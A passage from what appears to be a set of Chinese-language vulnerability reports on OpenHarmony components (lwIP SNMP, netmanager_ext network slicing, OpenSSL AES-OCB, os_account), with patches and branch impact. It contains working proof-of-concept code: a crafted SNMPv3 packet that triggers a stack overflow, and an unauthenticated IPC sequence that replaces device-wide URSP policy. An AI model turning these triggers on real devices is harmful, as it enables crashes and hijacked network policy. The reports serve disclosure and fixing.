  /* 树内缺陷调用（buf_max_len = tlv->value_len 而非常量 12） */
  return snmp_asn1_dec_raw(s, tlv->value_len, request->msg_authentication_parameters,
                           u16_value, tlv->value_len);
}

/* 修复版（上游 0c957ec0）：恢复断言 + 常量上限 */
static err_t parse_auth_params_fixed(struct snmp_request *request, struct snmp_pbuf_stream *s, struct snmp_asn1_tlv *tlv, u16_t *u16_value)
{
  memset(request->msg_authentication_parameters, 0, SNMP_V3_MAX_AUTH_PARAM_LENGTH);

  if (snmp_asn1_dec_tlv(s, tlv) != ERR_OK) return ERR_BUF;
  if (tlv->type != 0x04 /* OCTET STRING */) return ERR_VAL;

  if (tlv->value_len > SNMP_V3_MAX_AUTH_PARAM_LENGTH) return ERR_VAL;  /* 恢复的 IF_PARSE_ASSERT */

  return snmp_asn1_dec_raw(s, tlv->value_len, request->msg_authentication_parameters,
                           u16_value, SNMP_V3_MAX_AUTH_PARAM_LENGTH);
}

/* ---------- ASN.1 报文构造 ---------- */
static size_t put_tlv_hdr(u8_t *out, u8_t type, u8_t vlen)
{
  size_t n = 0;
  out[n++] = type;
  if (vlen < 128) {
    out[n++] = vlen;
  } else {
    out[n++] = 0x81;
    out[n++] = vlen;
  }
  return n;
}

int main(int argc, char **argv)
{
  if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
    fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
    return 2;
  }
  int control = !strcmp(argv[1], "control");
  int auth_len = control ? 12 : 64;   /* trigger：64 字节 auth param（>12） */

  /* securityParams 序列化：engineID(4) boots(1) time(1) userName(0) auth(64/12) priv(8) */
  u8_t sec_body[256];
  size_t n = 0;
  n += put_tlv_hdr(sec_body + n, 0x04, 4);
  memcpy(sec_body + n, "\x01\x02\x03\x04", 4); n += 4;           /* engineID */
  n += put_tlv_hdr(sec_body + n, 0x02, 1); sec_body[n++] = 0;     /* boots */
  n += put_tlv_hdr(sec_body + n, 0x02, 1); sec_body[n++] = 0;     /* time */
  n += put_tlv_hdr(sec_body + n, 0x04, 0);                        /* userName 空 */
  n += put_tlv_hdr(sec_body + n, 0x04, (u8_t)auth_len);           /* authParams ← 变量 */
  for (int i = 0; i < auth_len; i++) sec_body[n++] = (u8_t)(0xA0 + (i & 0x0F));
  n += put_tlv_hdr(sec_body + n, 0x04, 8);
  memset(sec_body + n, 0, 8); n += 8;                             /* privParams */

  /* 完整报文：SEQUENCE { INTEGER 3, globalData, OCTET STRING(sec_body) } */
  u8_t pkt[512];
  size_t m = 0;
  size_t sec_off;

  /* 占位外层 SEQUENCE 头（长度后回填） */
  size_t seq_at = m; m += put_tlv_hdr(pkt + m, 0x30, 0);
  /* version INTEGER 3 */
  m += put_tlv_hdr(pkt + m, 0x02, 1); pkt[m++] = 3;
  /* globalData SEQUENCE { msgID(1) msgMaxSize(1) msgFlags(1) secModel(1)=3 } */
  {
    u8_t gd[16]; size_t g = 0;
    g += put_tlv_hdr(gd + g, 0x02, 1); gd[g++] = 1;
    g += put_tlv_hdr(gd + g, 0x02, 1); gd[g++] = 0x40;
    g += put_tlv_hdr(gd + g, 0x04, 1); gd[g++] = 0x00;
    g += put_tlv_hdr(gd + g, 0x02, 1); gd[g++] = 3;
    m += put_tlv_hdr(pkt + m, 0x30, (u8_t)g);
    memcpy(pkt + m, gd, g); m += g;
  }
  /* securityParams OCTET STRING（内容为内层 SEQUENCE） */
  {
    u8_t inner[300]; size_t k = 0;
    k += put_tlv_hdr(inner + k, 0x30, (u8_t)n);
    memcpy(inner + k, sec_body, n); k += n;
    sec_off = m + 2;   /* OCTET STRING 值起始（头固定 2 字节：type+1B len） */
    m += put_tlv_hdr(pkt + m, 0x04, (u8_t)k);
    memcpy(pkt + m, inner, k); m += k;
  }
  /* 回填外层长度 */
  (void)put_tlv_hdr(pkt + seq_at, 0x30, (u8_t)(m - seq_at - 2));

  struct pbuf pb = { .len = (u16_t)m, .tot_len = (u16_t)m, .payload = pkt };

  /* 请求结构体放栈上（与 snmp_receive L289 同构） */
  struct snmp_request request;
  memset(&request, 0, sizeof(request));
  request.inbound_pbuf = &pb;

  /* 走到 msgAuthenticationParameters：跳过 version/globalData/securityParams 头
   * ——直接按树内解析顺序推 stream：
   * 外层 SEQ(头2B) → version TLV(3B) → globalData TLV 头+11B → secParams
   * 头(2B) → 内层 SEQ 头(2B) → engine/boots/time/user 各 TLV。 */
  struct snmp_pbuf_stream s;
  snmp_pbuf_stream_init(&s, &pb, (u16_t)sec_off, (u16_t)(pb.tot_len - sec_off));

  struct snmp_asn1_tlv tlv;
  u16_t u16_value = 0;
  err_t ret;

  /* 内层 SEQUENCE */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK || tlv.type != 0x30) { fprintf(stderr, "inner seq fail\n"); return 3; }
  /* engineID */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK) return 3;
  s.offset = (u16_t)(s.offset + tlv.value_len); s.length = (u16_t)(s.length - tlv.value_len);
  /* boots */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK) return 3;
  s.offset = (u16_t)(s.offset + tlv.value_len); s.length = (u16_t)(s.length - tlv.value_len);
  /* time */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK) return 3;
  s.offset = (u16_t)(s.offset + tlv.value_len); s.length = (u16_t)(s.length - tlv.value_len);
  /* userName */
  if (snmp_asn1_dec_tlv(&s, &tlv) != ERR_OK) return 3;
  s.offset = (u16_t)(s.offset + tlv.value_len); s.length = (u16_t)(s.length - tlv.value_len);

  g_write_count = 0;
  ret = parse_auth_params(&request, &s, &tlv, &u16_value);

  printf("case=lwip8836_%s auth_tlv_len=%d dec_raw_ret=%d write_count=%u field_len=%u\n",
         argv[1], auth_len, ret, g_write_count, u16_value);

  if (control) {
    /* control：写入 12 字节在界内 */
    printf("case=lwip8836_control done (no overflow, writes==12 expected)\n");
    return (g_write_count == 12) ? 0 : 9;
  } else {
    /* trigger：64 字节写入 12 字节栈数组 —— ASan 应在此报 stack-buffer-overflow。
     * 若 ASan 未启用，退化为静默越界；此处显式标记。 */
    printf("case=lwip8836_trigger wrote %u bytes into 12-byte stack array\n", g_write_count);
    return 0;
  }
}

```

**PoC 使用方法**：
wsl: cc -std=c11 -O1 -g -fsanitize=address cases/lwip_snmp_auth_param_stack_overflow/poc.c -o /tmp/poc && /tmp/poc trigger|control（trigger ASan stack-buffer-overflow；control write_count=12）

### 4. 影响分析

**影响的代码模块**：third_party/lwip

**影响的功能模块**：lwip

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 工作树检出（83886e 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

回移上游 0c957ec0（patch.diff 对树内 lwip 仓库 git apply --check 通过）：恢复 IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH) 并将 dec_raw 的 buf_max_len 改传 SNMP_V3_MAX_AUTH_PARAM_LENGTH。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/src/apps/snmp/snmp_msg.c b/src/apps/snmp/snmp_msg.c
--- a/src/apps/snmp/snmp_msg.c
+++ b/src/apps/snmp/snmp_msg.c
@@ -946,9 +946,9 @@ snmp_parse_inbound_frame(struct snmp_request *request)
     inbound_msgAuthenticationParameters_offset = pbuf_stream.offset;
     LWIP_UNUSED_ARG(inbound_msgAuthenticationParameters_offset);
     /* Read auth parameters */
-    /* IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH); */
+    IF_PARSE_ASSERT(tlv.value_len <= SNMP_V3_MAX_AUTH_PARAM_LENGTH);
     IF_PARSE_EXEC(snmp_asn1_dec_raw(&pbuf_stream, tlv.value_len, request->msg_authentication_parameters,
-                                    &u16_value, tlv.value_len));
+                                    &u16_value, SNMP_V3_MAX_AUTH_PARAM_LENGTH));
     request->msg_authentication_parameters_len = (u8_t)u16_value;
 
     /* msgPrivacyParameters */

```

---

## netmanager-ext-networkslice-missing-authz

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/netmanager_ext |
| 源码文件 | foundation/communication/netmanager_ext/services/networkslicemanager/src/networkslice_stub.cpp:32-67（7 个裸函数指针表项 + OnRemoteRequest 仅比对描述符） |
| 关键行号 | [32, 67] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-862 |

> 源码片段（`foundation/communication/netmanager_ext/services/networkslicemanager/src/networkslice_stub.cpp:32-67（7 个裸函数指针表项 + OnRemoteRequest 仅比对描述符）` 关键行号 [32, 67]，摘自案例目录 `source_snippet.txt`）：

```c

namespace OHOS {
namespace NetManagerStandard {
constexpr int32_t BUFFER_MAX = 65535;
NetworkSliceStub::NetworkSliceStub()
{
    memberFuncMap_[static_cast<uint32_t>(NetworkSliceInterfaceCode::SET_NETWORKSLICE_UEPOLICY)] =
        &NetworkSliceStub::OnSetNetworkSlicePolicy;
    memberFuncMap_[static_cast<uint32_t>(NetworkSliceInterfaceCode::NETWORKSLICE_INIT_UEPOLICY)] =
        &NetworkSliceStub::OnNetworkSliceInitUePolicy;
    memberFuncMap_[static_cast<uint32_t>(NetworkSliceInterfaceCode::NETWORKSLICE_ALLOWEDNSSAI_RPT)] =
        &NetworkSliceStub::OnNetworkSliceAllowedNssaiRpt;
    memberFuncMap_[static_cast<uint32_t>(NetworkSliceInterfaceCode::NETWORKSLICE_EHPLMN_RPT)] =
        &NetworkSliceStub::OnNetworkSliceEhplmnRpt;
    memberFuncMap_[static_cast<uint32_t>(NetworkSliceInterfaceCode::NETWORKSLICE_GETRSDBYDNN)] =
        &NetworkSliceStub::OnGetRouteSelectionDescriptorByDNN;
    memberFuncMap_[static_cast<uint32_t>(NetworkSliceInterfaceCode::NETWORKSLICE_GETRSDBYNETCAP)] =
        &NetworkSliceStub::OnGetRSDByNetCap;
    memberFuncMap_[static_cast<uint32_t>(NetworkSliceInterfaceCode::NETWORKSLICE_SETSASTATE)] =
        &NetworkSliceStub::OnSetSaState;
}

int32_t NetworkSliceStub::OnRemoteRequest(uint32_t code, MessageParcel &data, MessageParcel &reply,
    MessageOption &option)
{
    std::u16string myDescripter = NetworkSliceStub::GetDescriptor();
    std::u16string remoteDescripter = data.ReadInterfaceToken();
    if (myDescripter != remoteDescripter) {
        NETMGR_EXT_LOG_E("descriptor checked fail");
        return NETMANAGER_EXT_ERR_DESCRIPTOR_MISMATCH;
    }
    auto itFunc = memberFuncMap_.find(code);
    if (itFunc != memberFuncMap_.end()) {
        auto requestFunc = itFunc->second;
        if (requestFunc != nullptr) {
            return (this->*requestFunc)(data, reply);
        }
    }
    return IPCObjectStub::OnRemoteRequest(code, data, reply, option);
}

int32_t NetworkSliceStub::OnSetNetworkSlicePolicy(MessageParcel &data, MessageParcel &reply)
{
    NETMGR_EXT_LOG_I("NetworkSliceStub::OnSetNetworkSlicePolicy");

```

### 2. 漏洞详细描述

NetworkSliceStub 把 7 个事务挂在只存成员函数指针的表上（L32-48），OnRemoteRequest（L50-67）除接口描述符外不做任何调用者鉴别；描述符 OHOS.NetManagerStandard.INetworksliceService 是公开常量（i_networkslice_service.h:28）。samgr 的 GetSystemAbility 不校验调用者、sa_profile 无 permission 字段、networkslicemanager 整个目录（16 个 .cpp）0 处 CheckPermission/VerifyAccessToken/IsSystemCalling/IsSystemApp——三层闸门全空。事务 SET_NETWORKSLICE_UEPOLICY 直接被 NetworkSliceService::SetNetworkSliceUePolicy 发布并覆盖全网 URSP（mUePolicyMap[plmn]）。

**触发条件**：本地进程经 GetSystemAbility(8301) 取得代理（SELinux 域策略未核实），按公开描述符 OHOS.NetManagerStandard.INetworksliceService 填 WriteInterfaceToken，直接发事务 SET_NETWORKSLICE_UEPOLICY（或 INIT_UEPOLICY / SETSASTATE 等），数据为按 3GPP 编码的 URSP 字节。无需任何权限声明或用户交互。

**影响路径**：IPC 事务（7 个）→ NetworkSliceStub::OnRemoteRequest（仅比对接口描述符）→ memberFuncMap_ 分发 On* 处理函数

### 3. PoC 源代码

```c
/* PoC sketch for netmanager_ext_networkslice_missing_authz (CWE-862).
 *
 * The service is an OpenHarmony SystemAbility (SA 8301, process netmanager,
 * libnetworkslice_manager.z.so).  Any process that can obtain the SA proxy may
 * call the seven NetworkSliceStub transactions directly: OnRemoteRequest only
 * compares the public interface descriptor
 *   OHOS.NetManagerStandard.INetworksliceService  (i_networkslice_service.h:28)
 * and dispatches through a table of bare member-function pointers; neither the
 * stub (networkslice_stub.cpp:32-67) nor NetworkSliceService
 * (networkslice_service.cpp:188) checks the caller.
 *
 * This file is the client side of the missing-authorization path.  It cannot be
 * built outside an OpenHarmony tree (needs libipc / libsamgr / the INetworkslice
 * interface headers); build it inside the tree, e.g. against the networkslice
 * innerkits:
 *   OHOS.NetManagerStandard.INetworksliceService + GetSystemAbility(8301)
 *
 * For a source-only case there is no runtime harness in this repo: the PoC is
 * the documented call sequence below.  See:
 *   - docs/analysis/netmanager_ext_networkslice_missing_authz_20261210.md
 *   - cases/netmanager_ext_networkslice_missing_authz/case.json
 *
 * The transaction that matters for impact is SET_NETWORKSLICE_UEPOLICY: the
 * parcel carries a uint8 buffer (0 < size <= 65535) that is decoded as URSP
 * (3GPP TS 24.526) and overwrites mUePolicyMap[plmn] for the whole device.
 */

#include <cstdint>
#include <cstdio>
#include <vector>

/* ---- the following includes exist in an OH source tree ---------------------
#include "if_system_ability_manager.h"
#include "iservice_registry.h"
#include "system_ability_definition.h"       // NETWORKSLICE_MANAGER_SYS_ABILITY_ID (8301)
#include "i_networkslice_service.h"          // OHOS.NetManagerStandard.INetworksliceService
#include "ipc_skeleton.h"
#include "message_parcel.h"
---------------------------------------------------------------------------- */

/* Transaction codes of NetworkSliceInterfaceCode (networkslice_ipc_interface_code.h).
 * The enum order is also the wire code: OnRemoteRequest looks up memberFuncMap_
 * by the raw uint32_t sent in the parcel header. */
enum NetworkSliceCode : uint32_t {
    SET_NETWORKSLICE_UEPOLICY = 0,       /* write URSP -> overwrite mUePolicyMap[plmn] */
    NETWORKSLICE_ALLOWEDNSSAI_RPT = 1,   /* inject allowed-NSSAI report */
    NETWORKSLICE_INIT_UEPOLICY = 2,      /* reset UE policy to initial state */
    NETWORKSLICE_EHPLMN_RPT = 3,         /* inject EHPLMN report */
    NETWORKSLICE_GETRSDBYDNN = 4,        /* read route selection descriptor */
    NETWORKSLICE_GETRSDBYNETCAP = 5,     /* read route selection descriptor */
    NETWORKSLICE_SETSASTATE = 6,         /* switch the slice capability on/off */
};

/* Minimal description of the call sequence to run inside an OH process:
 *
 *   auto samgr = OHOS::SystemAbilityManagerClient::GetInstance().GetSystemAbilityManager();
 *   auto remote = samgr->GetSystemAbility(8301);          // no caller check in samgr
 *   OHOS::MessageParcel data, reply;
 *   data.WriteInterfaceToken(u"OHOS.NetManagerStandard.INetworksliceService");
 *   data.WriteInt32(static_cast<int32_t>(ursp.size()));   // 0 < size <= 65535
 *   for (uint8_t b : ursp) { data.WriteUint8(b); }        // URSP bytes (3GPP TS 24.526)
 *   remote->SendRequest(SET_NETWORKSLICE_UEPOLICY, data, reply, OHOS::MessageOption());
 *
 * Expected: NETMANAGER_EXT_SUCCESS; the device-wide URSP policy is replaced, so
 * every app's slice/DNN selection is now attacker-controlled.  No permission
 * declaration and no user interaction is involved on the client side.
 */

int main(void)
{
    std::printf("case=netmanager_ext_networkslice_missing_authz (source-level PoC)\n");
    std::printf("descriptor: OHOS.NetManagerStandard.INetworksliceService (SA 8301)\n");
    std::printf("transactions: SET_NETWORKSLICE_UEPOLICY=0 INIT_UEPOLICY=2 SETSASTATE=6 "
                "(all unauthenticated in networkslice_stub.cpp:32-67)\n");
    std::printf("build inside an OH tree and send the parcel sequence documented above\n");
    return 0;
}

```

**PoC 使用方法**：
依赖与运行参数以本案 PoC 文件注释、README 及验证驱动为准。

未提供经过独立复跑的完整命令时，报告保留为待补充状态。

### 4. 影响分析

**影响的代码模块**：foundation/communication/netmanager_ext

**影响的功能模块**：foundation/communication/netmanager_ext · services/networkslicemanager/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 4 = 源码实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

在 NetworkSliceStub::OnRemoteRequest 的 memberFuncMap_ 分发之前统一校验调用者身份，只放行电话数据栈（如 IsSystemCalling / 仅允许 cellular_data 的 token），或改用 netmanager_base 的带权限分发表写法：写类事务（SET_NETWORKSLICE_UEPOLICY、NETWORKSLICE_INIT_UEPOLICY、ALLOWEDNSSAI_RPT、EHPLMN_RPT、SETSASTATE）声明 Permission::CONNECTIVITY_INTERNAL，读类（GETRSDBYDNN、GETRSDBYNETCAP）声明 Permission::GET_NETWORK_INFO。本条仅给修改方向，未附可应用补丁（权限 API 接线需平台侧确认）。



---

## openssl_ocb_oneshot_iv_discard

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/openssl |
| 源码文件 | providers/implementations/ciphers/cipher_aes_ocb.c |
| 关键行号 | [497] |
| CVE 编号 | CVE-2026-45445 |
| CWE 分类 | CWE-325 |

> 源码片段（`providers/implementations/ciphers/cipher_aes_ocb.c` 关键行号 [497]，摘自案例目录 `source_snippet.txt`）：

```c
{
    return cipher_ocb_known_settable_ctx_params;
}

static int aes_ocb_cipher(void *vctx, unsigned char *out, size_t *outl,
                          size_t outsize, const unsigned char *in, size_t inl)
{
    PROV_AES_OCB_CTX *ctx = (PROV_AES_OCB_CTX *)vctx;

```

### 2. 漏洞详细描述

AES-OCB one-shot EVP_Cipher() path never flushes the buffered IV; when it is the first data operation, the effective OCB nonce is 0 regardless of the caller's IV — catastrophic nonce reuse under the same key, silent at the API level.

**触发条件**：AES-OCB 上下文此前无 streaming 调用，首次数据操作即使用 EVP_Cipher() 一次性接口（IV 仍缓冲未刷入）；OCB 有效 nonce 退化为 0，同密钥下造成 nonce 重用（one-shot 与 streaming 输出对比即可判读）。

**影响路径**：前提条件：产品/应用使用 AES-OCB 且经 EVP_Cipher() 一次性接口
加密（高吞吐批量加密的常见写法），且加密前未对该上下文做过
streaming 调用。攻击者无需直接权限：只要能观测/收集同密钥下
多条此形态的密文（网络流量、存储的加密记录），即可利用 OCB
nonce 重用攻破机密性；IV 由调用方正常轮换也无法缓解（被静默
丢弃）。是否需要用户交互取决于业务形态。

四、PoC & Exploit：

见附件 poc_ocb_iv.c 与运行验证记录.md（2×2 结果矩阵；密码学
等价对比法，环境 WSL2 Ubuntu 24.04、clang 18.1.3、OH 检出静态
构建）。本报告未构造针对真实业务密文的利用，nonce 重用的危害
为 OCB 模式公开密码学性质。

五、修复及缓解措施建议：

回移上游修复 843c9b94（附件 patch.diff 为窄化版，对 OH 检出
git apply --check 直接通过）：aes_ocb_cipher() 处理数据前检查
key_set 并调用 update_iv() 刷入缓冲 IV。建议同步引

### 3. PoC 源代码

```c
/*
 * CVE-2026-45445 运行验证 PoC — third_party_openssl AES-OCB EVP_Cipher() IV 丢弃
 *
 * 缺陷：aes_ocb_cipher()（OCB provider 的 OSSL_FUNC_CIPHER_CIPHER one-shot
 * 槽位）处理数据前不调用 update_iv()——调用方 IV 被静默丢弃，OCB
 * 有效 nonce 恒 0。上游修复：openssl/openssl 843c9b94（2026-06-09
 * 公告批次）。OH third_party_openssl（3.0.9 基线）为修复前形态。
 *
 * 两个观测场景（均对同一 (key, iv) 对比 one-shot 与 streaming 槽位）：
 *   S1 无 AAD：body 直接经 EVP_Cipher()（one-shot）vs
 *      EVP_EncryptUpdate/Final（streaming）。
 *      ——IV 丢弃的最纯粹观测：one-shot 从未走过任何 streaming 调用，
 *      修复前其加密 Offset 为 0，密文必然不同。
 *   S2 AAD 走 streaming、body 走 one-shot（上游修复测试描述的自然
 *      调用形态），两侧 body 后都正确 Final 再取 tag。
 * 判读：原版构建至少一个场景 ct/tag 不一致（缺陷观测，退出码 1）；
 *       补丁版两场景全一致（退出码 0）。
 */
#include <stdio.h>
#include <string.h>
#include <openssl/evp.h>

typedef struct { unsigned char ct[64]; unsigned char tag[16]; int ok; } Result;

static Result run(int oneshot_body, int with_aad)
{
    Result r = {{0}, {0}, 1};
    unsigned char key[32], iv[12], aad[16], pt[64], tmp[16];
    for (int i = 0; i < 32; i++) key[i] = (unsigned char)(i + 1);
    for (int i = 0; i < 12; i++) iv[i] = (unsigned char)(0xA0 + i);
    for (int i = 0; i < 16; i++) aad[i] = (unsigned char)(0x10 + i);
    for (int i = 0; i < 64; i++) pt[i] = (unsigned char)(i);

    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int len = 0, flen = 0;
    if (EVP_EncryptInit_ex(ctx, EVP_aes_256_ocb(), NULL, NULL, NULL) != 1
        || EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_AEAD_SET_IVLEN, 12, NULL) != 1
        || EVP_EncryptInit_ex(ctx, NULL, NULL, key, iv) != 1) {
        r.ok = 0; EVP_CIPHER_CTX_free(ctx); return r;
    }
    if (with_aad && EVP_EncryptUpdate(ctx, NULL, &len, aad, sizeof(aad)) != 1) {
        r.ok = 0; EVP_CIPHER_CTX_free(ctx); return r;
    }
    if (oneshot_body) {
        if (EVP_Cipher(ctx, r.ct, pt, sizeof(pt)) != (int)sizeof(pt)) {
            r.ok = -1; EVP_CIPHER_CTX_free(ctx); return r;
        }
    } else {
        if (EVP_EncryptUpdate(ctx, r.ct, &len, pt, sizeof(pt)) != 1) {
            r.ok = -2; EVP_CIPHER_CTX_free(ctx); return r;
        }
    }
    /* AEAD 收尾（tag 就绪）——两条路径统一走 Final */
    if (EVP_EncryptFinal_ex(ctx, tmp, &flen) != 1) {
        r.ok = -3; EVP_CIPHER_CTX_free(ctx); return r;
    }
    if (EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_AEAD_GET_TAG, 16, r.tag) != 1) {
        r.ok = -4;
    }
    EVP_CIPHER_CTX_free(ctx);
    return r;
}

static int scenario(int with_aad, const char *name)
{
    Result a = run(1, with_aad), b = run(0, with_aad);
    if (a.ok != 1 || b.ok != 1) {
        printf("%s SETUP_FAIL %d/%d\n", name, a.ok, b.ok);
        return 2;
    }
    int ct_eq = memcmp(a.ct, b.ct, sizeof(a.ct)) == 0;
    int tag_eq = memcmp(a.tag, b.tag, sizeof(a.tag)) == 0;
    printf("%s ct=%s tag=%s\n", name, ct_eq ? "SAME" : "DIFF", tag_eq ? "SAME" : "DIFF");
    return (ct_eq && tag_eq) ? 0 : 1;
}

int main(void)
{
    int s1 = scenario(0, "S1_noAAD_body_oneshot_vs_streaming");
    int s2 = scenario(1, "S2_AADstream_body_oneshot_vs_streaming");
    if (s1 == 0 && s2 == 0) {
        printf("VERDICT: OK (one-shot respects IV in both shapes)\n");
        return 0;
    }
    printf("VERDICT: VULNERABLE (one-shot output differs from streaming — IV discarded, effective nonce 0)\n");
    return 1;
}

```

**PoC 使用方法**：
运行级：./poc_orig：同一 (key, iv) 下 body 分别经 EVP_Cipher()（one-shot）与 EVP_CipherUpdate/Final（streaming）加密——S1（无 AAD，one-shot 为首次数据调用）原版 ct=DIFF tag=DIFF（one-shot 实际以 nonce-0 加密、丢弃调用方 IV）；S2（AAD 先 streaming）原版 SAME（佐证机理：仅 one-shot 为首次数据调用时 IV 被丢弃）；应用 patch.diff 重建 → 两场景全 SAME（修复生效）。

### 4. 影响分析

**影响的代码模块**：third_party/openssl

**影响的功能模块**：third_party/openssl · providers/implementations/ciphers

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 master 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 843c9b94（附件 patch.diff 为窄化版，对 OH 检出
git apply --check 直接通过）：aes_ocb_cipher() 处理数据前检查
key_set 并调用 update_iv() 刷入缓冲 IV。建议同步引入上游配套
测试（one-shot 与 streaming 交叉往返矩阵）。临时缓解：应用侧
避免对 AES-OCB 使用 EVP_Cipher() 一次性接口，改用
EVP_EncryptUpdate/EVP_EncryptFinal_ex 序列（streaming 槽位不受
影响）；或升级至上游公告列出的修复版本。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/providers/implementations/ciphers/cipher_aes_ocb.c b/providers/implementations/ciphers/cipher_aes_ocb.c
index 1f6da4b212296..329d4bfa3e17c 100644
--- a/providers/implementations/ciphers/cipher_aes_ocb.c
+++ b/providers/implementations/ciphers/cipher_aes_ocb.c
@@ -498,6 +498,19 @@ static int aes_ocb_cipher(void *vctx, unsigned char *out, size_t *outl,
         return 0;
     }
 
+    /*
+     * Mirror the streaming handler: refuse if the key has not been set,
+     * and push the buffered IV into the OCB context before any data is
+     * processed.  Without this, CRYPTO_ocb128_encrypt/decrypt runs with
+     * Offset_0 = 0 regardless of the caller's IV -- catastrophic
+     * (key, nonce) reuse, and a subsequent EVP_*Final_ex() emits a tag
+     * that is a function of (key, iv) only.
+     */
+    if (!ctx->key_set || !update_iv(ctx)) {
+        ERR_raise(ERR_LIB_PROV, PROV_R_CIPHER_OPERATION_FAILED);
+        return 0;
+    }
+
     if (!aes_generic_ocb_cipher(ctx, in, out, inl)) {
         ERR_raise(ERR_LIB_PROV, PROV_R_CIPHER_OPERATION_FAILED);
         return 0;

```

---

## osaccount-cj-setdataparameters-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/account/os_account |
| 源码文件 | frameworks/appaccount/cj/src/appaccount_parameter_parse.cpp:162-166 |
| 关键行号 | — |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`frameworks/appaccount/cj/src/appaccount_parameter_parse.cpp:162-166` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
    }
    return;
}

void SetDataParameters(CArrParameters parameters, WantParams &wantP)
{
    for (int i = 0; i < parameters.size; i++) {
        auto head = parameters.head + i;
        if (head->key == nullptr) {
            continue;
        }
        auto key = std::string(head->key);
        if (head->valueType == I32_TYPE) { // int32_t

```

### 2. 漏洞详细描述

SetDataParameters 以 parameters.size 作为循环边界，循环体内 `auto head = parameters.head + i; if (head->key == nullptr)`：parameters.head 本身未判空。CArrParameters 是 CJ 结构体 {CParameters *head; int64_t size;}，两字段由调用方填充；传 {head=NULL, size>0} 时 head + i 得到小地址，head->key 解引用即 SIGSEGV。

**触发条件**：调用 FfiAppAccountAppAccountManagerVerifyCredential 或 FfiAppAccountAppAccountManagerSetAuthenticatorProperties，把 options.parameters（或 properties）设为 {head=NULL, size>0}。两个调用方（ParseContextForVerifyCredential / ParseContextForSetAuthenticatorProperties）都只判 `size != 0` 即进入 SetDataParameters —— 这正是进循环的条件。

